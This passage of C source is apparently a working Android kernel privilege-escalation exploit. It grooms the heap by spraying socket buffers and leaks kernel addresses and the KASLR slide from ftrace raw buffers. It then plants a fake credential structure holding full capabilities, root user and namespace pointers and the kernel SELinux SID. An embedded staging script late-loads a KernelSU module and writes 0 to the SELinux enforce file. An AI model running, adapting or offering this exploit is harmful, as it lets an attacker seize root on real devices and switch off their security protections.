        "PREF=$(cat /data/local/tmp/.rr/preferred_pkg 2>/dev/null | tr -d '\\r\\n')\n"
        "PKGS=\"$PREF me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra com.sukisu.nova com.resukisu.resukisu org.rouyashiki.yukisu\"\n"
        "KMI=";
    static const char script_tail[] =
        "\n"
        "KSUD=''\n"
        "PKG=''\n"
        "APK=''\n"
        "lib_for() {\n"
        "  d=$(dirname \"$1\")\n"
        "  for c in \"$d/lib/arm64/libksud.so\" "
        "\"$d/lib/arm64-v8a/libksud.so\"; do\n"
        "    if [ -x \"$c\" ]; then echo \"$c\"; return 0; fi\n"
        "  done\n"
        "  [ -d \"$d/lib/arm64\" ] || return 1\n"
        "  for c in $(find \"$d/lib/arm64\" -name '*.so' -size +2M "
        "2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    echo \"$c\"; return 0\n"
        "  done\n"
        "  return 1\n"
        "}\n"
        "# Preferred package first, resolved from the filesystem only:\n"
        "# `pm` goes through app_process/binder and can fail under the\n"
        "# fake-cred worker (invalid uid to system_server), which used\n"
        "# to drop through to the find-based fallback and pick\n"
        "# whichever libksud.so came first in traversal order,\n"
        "# ignoring the preference.\n"
        "if [ -n \"$PREF\" ]; then\n"
        "  for d in /data/app/*/${PREF}-*/; do\n"
        "    [ -d \"$d\" ] || continue\n"
        "    c=$(lib_for \"$d/base.apk\") && { KSUD=\"$c\"; PKG=\"$PREF\"; "
        "APK=\"$d/base.apk\"; break; }\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$KSUD\" ]; then\n"
        "for p in $PKGS; do\n"
        "  a=$(pm path \"$p\" 2>/dev/null | head -n1 | cut -d: -f2)\n"
        "  [ -n \"$a\" ] || continue\n"
        "  [ -n \"$APK\" ] || { APK=\"$a\"; PKG=\"$p\"; }\n"
        "  c=$(lib_for \"$a\") && { KSUD=\"$c\"; PKG=\"$p\"; APK=\"$a\"; "
        "break; }\n"
        "done\n"
        "fi\n"
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -name libksud.so 2>/dev/null | "
        "grep '/lib/arm64'); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -path '*/lib/arm64/*.so' "
        "-size +2M 2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$KSUD\" ]; then\n"
        "  for line in $(pm list packages --user 0 -f 2>/dev/null); do\n"
        "    a=${line#package:}; a=${a%=*}\n"
        "    c=$(lib_for \"$a\") || continue\n"
        "    KSUD=\"$c\"; APK=\"$a\"; PKG=${line##*=}\n"
        "    break\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$KSUD\" ] && [ -n \"$APK\" ] && "
        "command -v unzip >/dev/null 2>&1; then\n"
        "  for e in lib/arm64-v8a/libksud.so lib/arm64/libksud.so; do\n"
        "    unzip -p \"$APK\" \"$e\" > /data/local/tmp/.rr/libksud.so 2>/dev/null\n"
        "    if [ -s /data/local/tmp/.rr/libksud.so ]; then\n"
        "      chmod 755 /data/local/tmp/.rr/libksud.so\n"
        "      KSUD=/data/local/tmp/.rr/libksud.so\n"
        "      break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  for c in /data/local/tmp/ksud /data/adb/ksu/bin/ksud; do\n"
        "    if [ -x \"$c\" ]; then KSUD=\"$c\"; break; fi\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$PKG\" ]; then\n"
        "  for p in $PKGS; do\n"
        "    if pm list packages --user 0 2>/dev/null | "
        "grep -qx \"package:$p\"; then PKG=\"$p\"; break; fi\n"
        "  done\n"
        "fi\n"
        "[ -n \"$PKG\" ] || PKG=me.weishu.kernelsu\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  echo \"[ksu] ksud missing (tried: $PKGS, any user-0 package "
        "with libksud.so, /data/local/tmp/ksud, /data/adb/ksu/bin/ksud)\"\n"
        "  echo KSU_MISSING\n"
        "  exit 1\n"
        "fi\n"
        "KSUVER=$(\"$KSUD\" --version 2>&1 | head -n1)\n"
        "echo \"[ksu] manager=$PKG ksud=$KSUD version=$KSUVER\"\n"
        "loaded() { grep -q '^kernelsu ' /proc/modules; }\n"
        "try_load() {\n"
        "  echo \"[ksu] late-load $*\"\n"
        "  \"$KSUD\" late-load \"$@\" 2>&1\n"
        "  echo \"[ksu] late-load rc=$?\"\n"
        "  loaded && return 0\n"
        "  sleep 0.5\n"
        "  return 1\n"
        "}\n"
        "PRELOADED=0\n"
        "loaded && PRELOADED=1\n"
        "if [ \"$PRELOADED\" = 0 ]; then\n"
        "  try_load --kmi \"$KMI\" --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" --package-name \"$PKG\" || \\\n"
        "  try_load --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" || \\\n"
        "  try_load\n"
        "fi\n"
        "i=0\n"
        "while [ $i -lt 100 ]; do\n"
        "  loaded && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if loaded; then\n"
        "  want=$(echo \"$KSUVER\" | "
        "sed -n 's/.*uapi: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  got=$(\"$KSUD\" debug info 2>/dev/null | "
        "sed -n 's/^uapi_version: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  echo \"[ksu] uapi manager=${want:-?} kernel=${got:-?} "
        "preloaded=$PRELOADED\"\n"
        "  if [ -n \"$want\" ] && [ -n \"$got\" ] && "
        "[ \"$want\" != \"$got\" ]; then\n"
        "    echo \"[ksu] loaded module is incompatible (uapi $got, "
        "manager needs $want); reboot, then run again\"\n"
        "    echo KSU_STALE\n"
        "  else\n"
        "    echo KSU_LOADED\n"
        "  fi\n"
        "else\n"
        "  echo KSU_MISSING\n"
        "fi\n"
        "echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "echo \"[ksu] enforce=$(getenforce)\"\n";
    mkdir("/data/local/tmp/.rr", 0700);
    int fd = open("/data/local/tmp/.rr/stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0700);

    if (fd < 0)
        return;
    (void)!write(fd, script_head, sizeof(script_head) - 1);
    (void)!write(fd, KMI, strlen(KMI));
    (void)!write(fd, script_tail, sizeof(script_tail) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/.rr/stage.sh", 0700);
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != (int)SLAB_ORDER)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    if (atomic_load(&g_stop_spray))
        return NULL;
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (g_known_base)
            base = g_base;
        else if (!base)
            base = g_base;
        if (!base || base < LINEAR_MIN || base > LINEAR_MAX)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < LINEAR_MAX)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & SLAB_MASK;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & SLAB_MASK) == vslab)
            slab_own++;
    {
        unsigned long long bpfn = 0;

        if (pair_slab_pfn(raw, (size_t)n, etid, vslab, &bpfn))
        {
            logf("[+] plant%d pair pfn=%#llx base_vote=%#llx pair_base=%#llx "
                 "agree=%d\n", tag, bpfn, g_base,
                 vslab - (bpfn << PAGE_SHIFT),
                 (vslab - (bpfn << PAGE_SHIFT)) == g_base);
            pfn = bpfn;
        }
        else
        {
            pfn = (V - g_base) >> PAGE_SHIFT;
            logf("[+] plant%d pair missing; base pfn=%#llx\n", tag, pfn);
        }
    }
    slab_pfn = pfn & ~((1ULL << SLAB_ORDER) - 1);
    g_slide = site0 - STATIC_TIMER_SITE;
    if (!slide_sane(g_slide))
    {
        /* Assumed static block is wrong (or known-slide env is stale
         * for this boot). Refuse to plant: derived statics would be
         * off by megabytes into live kernel data. */
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d insane slide=%#llx (site0=%#llx static=%#llx); refusing to plant\n",
             tag, g_slide, site0, STATIC_TIMER_SITE);
        g_slide = 0;
        return;
    }

    {
        size_t off = (size_t)((V & SLAB_OFF_MASK) + KITIMER_IT_OFF);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & SLAB_MASK;
            size_t cb = off + FAKE_CRED_OFF;
            size_t p = cb;
            unsigned long long *c = (unsigned long long *)(payload + cb);
            size_t blob = 0;
            size_t cand[] = {SLAB_SIZE - 0x100, SLAB_SIZE / 2,
                             SLAB_SIZE - SLAB_SIZE / 4, SLAB_SIZE / 4,
                             0x100, 0x0};
            int fit = 0;

            if (p + CRED_REQ > SLAB_SIZE)
            {
                logf("[-] plant%d fake cred spills p=%#zx; retryable\n",
                     tag, p);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > SLAB_SIZE)
                    continue;
                if (b + 0x40 <= off || cb + CRED_REQ <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            if (build_payload(payload, off,
                              V + KITIMER_IT_OFF + FAKE_CRED_OFF, target) ||
                cb + CRED_REQ > SLAB_SIZE)
            {
                logf("[-] plant%d payload out of bounds (off=%#zx); retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            c[0] = 0x0000000000000001ULL;
            if (CRED_UID_OFF == 8)
            {
                /* 6.6+ cred (6.6 and 6.18 share this layout): usage is 8
                 * bytes, uid/gid at 0x8, euid at 0x18, securebits at 0x28,
                 * caps at 0x30..0x50, security at 0x80, user at 0x88,
                 * user_ns at 0x90, ucounts at 0x98, group_info at 0xa0. */
                for (int i = 1; i <= 5; i++)
                    c[i] = 0;
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP;
                *(unsigned long long *)(payload + cb + 0x80) =
                    page + blob;
                *(unsigned long long *)(payload + cb + 0x88) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0x90) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0x98) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0xa0) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            else
            {
                /* 6.1 cred: usage+uid in c[0], caps at 0x28..0x48,
                 * security at 0x78. */
                for (int i = 1; i <= 4; i++)
                    c[i] = 0;
                for (int i = 5; i <= 9; i++)
                    c[i] = FULLCAP;
                c[10] = 0;
                *(unsigned long long *)(payload + cb + 0x78) =
                    page + blob;
                *(unsigned long long *)(payload + cb + 0x80) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0x88) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0x90) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + cb + 0x98) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            /* SELinux task_security_struct: osid at +0, sid at +4. */
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred node=%#zx cb=%#zx blob=%#zx "
                 "sec=%#llx\n", tag, off, cb, blob, page + blob);
        }
        else if (build_payload(payload, off, 0, target))
        {
            logf("[-] plant%d payload out of bounds (off=%#zx); retryable\n",
                 tag, off);
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            payload = NULL;
            res->retry = 1;
            return;
        }
        slab_usage("pre-exec");
        logf("[+] plant%d mode=%s V=%#llx node=%#llx fake=%#llx target=%#llx "
             "pfn=%#llx slab=%#llx slide=%#llx recs=%d slab_own=%d "
             "base=%#llx\n",
             tag, mode == 2 ? "fake" : "zero", V,
             V + KITIMER_IT_OFF,
             mode == 2 ? V + KITIMER_IT_OFF + FAKE_CRED_OFF : 0, target,
             pfn, slab_pfn, g_slide, nrec, slab_own, g_base);
    }

    trace_start();
    logf("[+] plant%d trace restarted for pfn=%#llx\n", tag, slab_pfn);

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; killing and retrying\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        sleep(1);
        res->retry = 1;
        free(payload);
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; zombie held (retryable)\n", tag);
        /* Never reap a non-SIGKILL zombie blindly: its timer state is
         * unknown. Hold it, but do not park the whole run yet. */
        g_held++;
        res->retry = 1;
        free(payload);
        return;
    }
    atomic_store(&g_burst, 1);
    atomic_store(&g_burst2, 1);
    long t1 = now_ms();
    int hit = 0;

    /* Healthy bursts hit in 40-450ms; 4s bounds a missed burst. */
    while (!hit && now_ms() - t1 < 4000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        /* Missed burst: hold the zombie and retry with a fresh victim. */
        logf("[-] plant%d burst missed; holding zombie (retryable)\n", tag);
        g_held++;
        /* Brief settle before the next victim. */
        sleep(1);
        res->retry = 1;
        free(payload);
        return;
    }

    usleep(1000);
    logf("[+] plant%d reaping T=%d node=%#llx mode=%s payload_off=%#zx "
         "target=%#llx\n", tag, T, V + KITIMER_IT_OFF,
         mode == 2 ? "fake" : "zero",
         (size_t)((V & SLAB_OFF_MASK) + KITIMER_IT_OFF), target);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = mode == 2 ? V + KITIMER_IT_OFF + FAKE_CRED_OFF
                       : V + KITIMER_IT_OFF;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

static void run_probe(unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS], kept[NTIMERS];
    unsigned long long site0 = 0, V, vslab, pfn = 0;
    int ready_p[2], ack_p[2], tid_p[2];
    int nkeep = 0, nrec, slab_own = 0;

    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p))
        return;
    pid_t T = fork();
    if (T < 0)
        return;
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = -1;
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] probe trigger never ready\n");
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] probe ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] probe exec tid not received\n");

    long n = read_cpu(g_cpu, raw, 48u << 20);
    trace_stop();
    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (nrec && site0)
    {
        unsigned long long base = plant_base(raw, (size_t)n, etid, ptrs, nrec,
                                             &slab_own, &slab_own);

        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < LINEAR_MAX)
                kept[nkeep++] = ptrs[i];
        logf("[probe] recs=%d site=%#llx slide=%#llx base=%#llx kept=%d\n",
             nrec, site0, site0 - STATIC_TIMER_SITE, base, nkeep);
        {
            int a264 = 0, a256 = 0, a128 = 0;

            for (int i = 0; i < nkeep; i++)
            {
                unsigned long long o = kept[i] & SLAB_OFF_MASK;

                if (o % 264 == 0)
                    a264++;
                if (o % 256 == 0)
                    a256++;
                if (o % 128 == 0)
                    a128++;
            }
            logf("[probe] align mod264=%d mod256=%d mod128=%d of %d\n",
                 a264, a256, a128, nkeep);
        }
        if (nkeep > VICTIM_IDX)
        {
            V = kept[VICTIM_IDX];
            vslab = V & SLAB_MASK;
            logf("[probe] V=%#llx off=%#llx node_off=%#llx fake=%#llx "
                 "mod264=%llu mod256=%llu\n", V, V & SLAB_OFF_MASK,
                 (V & SLAB_OFF_MASK) + KITIMER_IT_OFF,
                 (V & SLAB_OFF_MASK) + KITIMER_IT_OFF + FAKE_CRED_OFF,
                 (V & SLAB_OFF_MASK) % 264, (V & SLAB_OFF_MASK) % 256);
            if (pair_slab_pfn(raw, (size_t)n, etid, vslab, &pfn))
                logf("[probe] pair pfn=%#llx pair_base=%#llx agree=%d\n",
                     pfn, vslab - (pfn << PAGE_SHIFT),
                     (vslab - (pfn << PAGE_SHIFT)) == base);
            else
                logf("[probe] pair missing\n");
        }
        else
        {
            logf("[-] probe victim index missing (kept=%d)\n", nkeep);
        }
    }
    else
    {
        logf("[-] probe victim not captured (recs=%d)\n", nrec);
    }
    kill(T, SIGKILL);
    waitpid(T, NULL, 0);
    logf("[probe] done; no timer armed, no stale node\n");
}

static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        {
        int st;
        pid_t w = waitpid(p, &st, WNOHANG);
        if (w == p)
        logf("[cred] child %d died status=%#x\n", p, st);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
